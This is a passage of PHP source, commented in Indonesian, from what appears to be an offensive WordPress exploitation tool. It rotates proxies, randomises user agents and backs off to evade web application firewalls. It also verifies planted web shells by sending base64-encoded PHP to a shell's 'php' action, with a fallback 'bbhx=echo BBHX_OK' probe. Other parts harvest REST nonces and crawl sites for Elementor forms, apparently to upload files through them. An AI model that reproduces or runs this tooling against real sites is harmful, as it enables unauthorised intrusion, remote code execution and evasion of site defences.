                $this->proxy_idx = $idx;
                return $p;
            }
        }
        $best = 0; $bestT = null;
        foreach ($this->proxies as $idx => $p) {
            $t = $this->proxy_cdown_until[$p] ?? 0;
            if ($bestT === null || $t < $bestT) { $bestT = $t; $best = $idx; }
        }
        $wait = min(10.0, max(0.0, (float) $bestT - microtime(true)));
        if ($wait > 0) usleep((int) round($wait * 1000000));
        $this->proxy_idx = (int) $best;
        return $this->proxies[$this->proxy_idx];
    }

    private function advance_proxy() {
        if (count($this->proxies) > 1) $this->proxy_idx = ($this->proxy_idx + 1) % count($this->proxies);
    }

    /** tandai proxy kena WAF: cooldown berlipat per streak, lalu pindah ke proxy berikutnya. */
    private function mark_proxy_waf($proxy, $now) {
        if ($proxy === null) return;
        $this->proxy_streak[$proxy] = (int) ($this->proxy_streak[$proxy] ?? 0) + 1;
        if ($this->proxy_cooldown > 0) {
            $mult = 1 << min(4, $this->proxy_streak[$proxy] - 1);
            $this->proxy_cdown_until[$proxy] = $now + $this->proxy_cooldown * $mult;
        }
        $this->advance_proxy();
    }

    /** jeda sebelum retry setelah kena WAF: backoff eksponensial + jitter, atau Retry-After (maks 5 dtk). */
    private function waf_wait_ms($attempt, array $waf = []) {
        $base = max(0, (int) $this->waf_backoff_ms);
        $wait = $base > 0 ? min(8000, $base * (1 << min(3, max(0, $attempt - 1)))) : 0;
        if (isset($waf['retry_after']) && $waf['retry_after'] !== null) {
            $wait = max($wait, min(5000, (int) $waf['retry_after'] * 1000));
        }
        if ($base > 0) $wait += random_int(0, max(1, intdiv($base, 2)));
        return $wait;
    }

    /** jeda antar request: delay + jitter + rate limit (min interval). */
    public function throttle() {
        $ago = $this->last_req_at > 0 ? (microtime(true) - $this->last_req_at) * 1000 : null;
        $wait = bbhx_stealth_wait_ms([
            'delay_ms' => $this->delay_ms, 'jitter_ms' => $this->jitter_ms, 'rate' => $this->rate,
        ], mt_rand() / mt_getrandmax(), $ago);
        if ($wait > 0) usleep($wait * 1000);
        $this->last_req_at = microtime(true);
    }

    /** pasang proxy (+ UA + header stealth) ke handle curl; $headers = header request user (digabung, bukan ditimpa). $proxy null = auto pilih dari pool. */
    public function apply_curl($ch, $headers = null, $proxy = null) {
        if ($proxy === null) $proxy = $this->pick_proxy();
        if ($proxy !== null && $proxy !== '') bbhx_curl_proxy($ch, $proxy);
        if ($headers !== null) {
            $req = is_array($headers) ? $headers : [];
            if ($this->extra_headers) {
                $have = [];
                foreach ($req as $hh) $have[strtolower(trim(explode(':', (string) $hh, 2)[0]))] = true;
                foreach ($this->extra_headers as $eh) {
                    $nm = strtolower(trim(explode(':', $eh, 2)[0]));
                    if (!isset($have[$nm])) { $req[] = $eh; $have[$nm] = true; }
                }
            }
            curl_setopt($ch, CURLOPT_HTTPHEADER, array_values(array_filter($req)));
        }
    }

    public function u($path) { return $this->base . '/' . ltrim((string) $path, '/'); }

    /** URL relatif (mis. hasil elFinder "/wp-content/plugins/.../lib/php/../files/x.php") -> absolut + rapikan ".." */
    public function abs($url) {
        $url = (string) $url;
        if ($url === '') return '';
        if (preg_match('#^https?://#i', $url)) return preg_replace('#/[^/]+/\.\./#', '/', $url);
        $url = preg_replace('#/[^/]+/\.\./#', '/', $url);
        if ($url[0] === '/') {
            $p = parse_url($this->base);
            $origin = ($p['scheme'] ?? 'http') . '://' . ($p['host'] ?? '') . (isset($p['port']) ? ':' . $p['port'] : '');
            return $origin . $url;
        }
        return $this->base . '/' . ltrim($url, '/');
    }

    public function reset_cookies() { @unlink($this->cookieFile); }

    public function has_cookie($needle) {
        if (!is_file($this->cookieFile)) return false;
        foreach (file($this->cookieFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) as $line) {
            if ($line === '') continue;
            if ($line[0] === '#') {
                if (starts_with($line, '#HttpOnly_')) $line = substr($line, 1);
                else continue;
            }
            $parts = explode("\t", $line);
            if (count($parts) >= 7 && has($parts[5], $needle)) return true;
        }
        return false;
    }

    public function request($url, $post = null, $files = null, $headers = []) {
        global $G;
        $delta = ['requests' => 0, 'retries' => 0, 'waf_kinds' => [], 'proxies' => []];
        $deltaProxy = function ($p, $field) use (&$delta) {
            $k = $p !== null ? (string) bbhx_stealth_mask_proxy($p) : '-';
            if (!isset($delta['proxies'][$k])) $delta['proxies'][$k] = ['ok' => 0, 'waf' => 0, 'conn_fail' => 0];
            $delta['proxies'][$k][$field]++;
        };
        $poolN = count($this->proxies);
        $wafLeft = $this->waf_retries;
        $connLeft = $poolN > 1 ? min($poolN - 1, $this->waf_retries + 1) : 0;
        $attempt = 0;
        $res = null;
        while (true) {
            $attempt++;
            $this->throttle();
            $proxyUsed = $this->pick_proxy();
            $ch = curl_init();
            $hdrs = [];
            curl_setopt($ch, CURLOPT_HEADERFUNCTION, function ($ch, $h) use (&$hdrs) {
                $p = explode(':', $h, 2);
                if (count($p) === 2) $hdrs[strtolower(trim($p[0]))] = trim($p[1]);
                return strlen($h);
            });
            curl_setopt_array($ch, [
                CURLOPT_URL            => $url,
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_FOLLOWLOCATION => true,
                CURLOPT_MAXREDIRS      => 10,
                CURLOPT_TIMEOUT        => $this->timeout,
                CURLOPT_CONNECTTIMEOUT => min(10, $this->timeout),
                CURLOPT_USERAGENT      => $this->pick_ua(),
                CURLOPT_COOKIEJAR      => $this->cookieFile,
                CURLOPT_COOKIEFILE     => $this->cookieFile,
                CURLOPT_ENCODING       => '',
                CURLOPT_SSL_VERIFYPEER => false,
                CURLOPT_SSL_VERIFYHOST => 0,
            ]);
            $this->apply_curl($ch, $headers, $proxyUsed);
            if ($post !== null) {
                curl_setopt($ch, CURLOPT_POST, true);
                curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
            }
            if ($files !== null) {
                curl_setopt($ch, CURLOPT_POST, true);
                curl_setopt($ch, CURLOPT_POSTFIELDS, $files);
            }
            $t0     = microtime(true);
            $resp   = curl_exec($ch);
            $t1     = microtime(true);
            $code   = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
            $effUrl = (string) curl_getinfo($ch, CURLINFO_EFFECTIVE_URL);
            $err    = curl_error($ch);
            curl_close($ch);
            $delta['requests']++;
            $now = microtime(true);
            if ($resp === false) {
                $G['http_last_error'] = $err;
                $deltaProxy($proxyUsed, 'conn_fail');
                dbg("curl error: $err ($url)" . ($proxyUsed ? ' via ' . bbhx_stealth_mask_proxy($proxyUsed) : ''));
                // proxy pool: proxy mati/konek gagal -> cooldown + coba proxy berikutnya
                if ($connLeft > 0 && $poolN > 1 && $proxyUsed !== null) {
                    $connLeft--;
                    if ($this->proxy_cooldown > 0 && (!isset($this->proxy_cdown_until[$proxyUsed]) || $this->proxy_cdown_until[$proxyUsed] < $now)) {
                        $this->proxy_cdown_until[$proxyUsed] = $now + max(15, min(300, $this->proxy_cooldown));
                    }
                    $this->advance_proxy();
                    $delta['retries']++;
                    continue;
                }
                if ($poolN > 1) $this->advance_proxy();
                $res = ['code' => 0, 'body' => '', 'headers' => $hdrs, 'url' => $effUrl ?: $url, 'error' => $err,
                    't0' => $t0, 't1' => $t1, 'time' => $t1 - $t0, 'proxy' => $proxyUsed, 'waf' => null, 'attempts' => $attempt];
                break;
            }
            $G['http_last_error'] = null;
            $waf = bbhx_waf_detect($code, $hdrs, $resp);
            if ($waf !== null) {
                $deltaProxy($proxyUsed, 'waf');
                $delta['waf_kinds'][] = (string) $waf['kind'];
                dbg('WAF ' . $waf['kind'] . ' (' . $waf['reason'] . ') HTTP ' . $code . ' @ ' . $url
                    . ($proxyUsed ? ' via ' . bbhx_stealth_mask_proxy($proxyUsed) : '') . ' — attempt ' . $attempt);
                $this->mark_proxy_waf($proxyUsed, $now);
                if ($wafLeft > 0) {
                    $wafLeft--;
                    $wait = $this->waf_wait_ms($attempt, $waf);
                    if ($wait > 0) usleep($wait * 1000);
                    $delta['retries']++;
                    continue;
                }
            } else {
                $deltaProxy($proxyUsed, 'ok');
                if ($poolN > 1) $this->advance_proxy();
            }
            $res = ['code' => $code, 'body' => $resp, 'headers' => $hdrs, 'url' => $effUrl ?: $url, 'error' => null,
                't0' => $t0, 't1' => $t1, 'time' => $t1 - $t0, 'proxy' => $proxyUsed,
                'waf' => $waf !== null ? (string) $waf['kind'] : null, 'attempts' => $attempt];
            break;
        }
        bbhx_http_stats_add($delta);
        return $res;
    }
}


// ------------------------------------------------------------------ state & verify
function state_file($base) { return sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_state_' . md5($base) . '.json'; }
function load_state($base) {
    $f = state_file($base);
    if (!is_file($f)) return [];
    $j = json_decode((string) file_get_contents($f), true);
    return is_array($j) ? $j : [];
}
function save_state($base, array $s) {
    file_put_contents(state_file($base), json_encode($s, JSON_PRETTY_PRINT));
}

/**
 * Probe verify shell v4: aksi `php` + marker acak yang GAK muncul di request (base64 doang).
 * Halaman 404/soft-404 yang cuma mantulin URL/query (`?bbhx=echo BBHX_OK`) gak bisa lolos.
 * Return ['url' => <url aksi php>, 'token' => <marker yang harus muncul di body>].
 */
function verify_shell_probe(Http $h, $url) {
    $tok = 'BBHX_OK_' . bin2hex(random_bytes(5));
    $code = 'echo ' . var_export($tok, true) . ';';
    return [
        'url'   => shell_url_action($url, 'php', ['c' => base64_encode($code)]),
        'token' => $tok,
    ];
}

/** Body balasan verify shell lama (v1/v2/v3, raw `echo BBHX_OK`): wajib output polos, bukan halaman HTML yang mantulin query. */
function verify_shell_body_ok($body) {
    $b = trim((string) $body);
    if ($b === 'BBHX_OK') return true;
    return strpos($b, 'BBHX_OK') === 0 && strlen($b) < 200 && !has($b, '<') && stripos($b, 'bbhx=') === false;
}

function verify_shell(Http $h, $url) {
    if (!$url) return false;
    // 1) shell v4: aksi php + token acak (token gak ada di URL -> aman dari 404 page yang mantulin query)
    $p = verify_shell_probe($h, $url);
    $r = $h->request($p['url']);
    if ($r['code'] === 200 && has($r['body'], $p['token'])) return true;
    // 2) fallback shell lama: raw echo BBHX_OK, body wajib polos
    $r2 = $h->request($url . (has($url, '?') ? '&' : '?') . 'bbhx=' . urlencode('echo BBHX_OK'));
    return $r2['code'] === 200 && verify_shell_body_ok($r2['body']);
}

function get_rest_nonce(Http $h) {
    $r = $h->request($h->u('/wp-admin/'));
    if ($r['code'] === 200 && preg_match('/"nonce"\s*:\s*"([a-f0-9]+)"/', $r['body'], $m)) return $m[1];
    $r2 = $h->request($h->u('/wp-admin/admin-ajax.php?action=rest-nonce'));
    if ($r2['code'] === 200 && preg_match('/^[a-f0-9]{4,}$/', trim($r2['body']))) return trim($r2['body']);
    return null;
}


function bbhx_fetch_page(Http $h, $url) {
    static $cache = [];
    $key = (string) $url;
    if (!array_key_exists($key, $cache)) $cache[$key] = $h->request($key);
    return $cache[$key];
}

/** daftar URL halaman yg mungkin memuat form Elementor (home, REST pages/posts, link homepage, sitemap) */
function bbhx_page_urls(Http $h, $max = 40) {
    $urls = [];
    $add = function ($u) use (&$urls, $h, $max) {
        if (count($urls) >= $max) return;
        $u = html_entity_decode(trim((string) $u), ENT_QUOTES, 'UTF-8');
        if ($u === '') return;
        if (starts_with($u, '/')) $u = $h->abs($u);
        if (!preg_match('#^https?://#i', $u)) return;
        $hp = parse_url($h->base); $up = parse_url($u);
        if (strcasecmp($hp['host'] ?? '', $up['host'] ?? '') !== 0) return;
        if (preg_match('#/(wp-admin|wp-content|wp-includes|wp-json|wp-login\.php|xmlrpc\.php|feed)(/|$|\?)#i', $u)) return;
        $urls[$u] = true;
    };
    $add($h->base . '/');
    foreach (['pages' => 30, 'posts' => 10] as $type => $n) {
        foreach (['/?rest_route=/wp/v2/' . $type, '/wp-json/wp/v2/' . $type] as $ep) {
            $sep = has($ep, '?') ? '&' : '?';
            $r = $h->request($h->u($ep . $sep . 'per_page=' . $n . '&_fields=id,link'));
            if ($r['code'] !== 200) continue;
            $j = json_decode($r['body'], true);
            if (!is_array($j)) continue;
            foreach ($j as $p) { if (!empty($p['link'])) $add($p['link']); }
            break; // endpoint ini jalan
        }
    }
    if (count($urls) <= 1) {
        // REST mati/diblok -> fallback: link internal di homepage + sitemap
        $home = bbhx_fetch_page($h, $h->base . '/');
        if (preg_match_all('/href=["\']([^"\']+)["\']/i', $home['body'], $m)) {
            foreach ($m[1] as $u) $add($u);
        }
        foreach (['/wp-sitemap.xml', '/sitemap.xml', '/sitemap_index.xml'] as $sm) {
            $r = $h->request($h->u($sm));
            if ($r['code'] === 200 && has($r['body'], '<loc>')) {
                if (preg_match_all('#<loc>\s*([^<\s]+)\s*</loc>#i', $r['body'], $m)) {
                    foreach ($m[1] as $u) $add($u);
                }
                break;
            }
        }
    }
    return array_keys($urls);
}

/** kirim submit form Elementor; $files = ['form_fields[file][1]' => CURLFile|CURLStringFile, ...] */

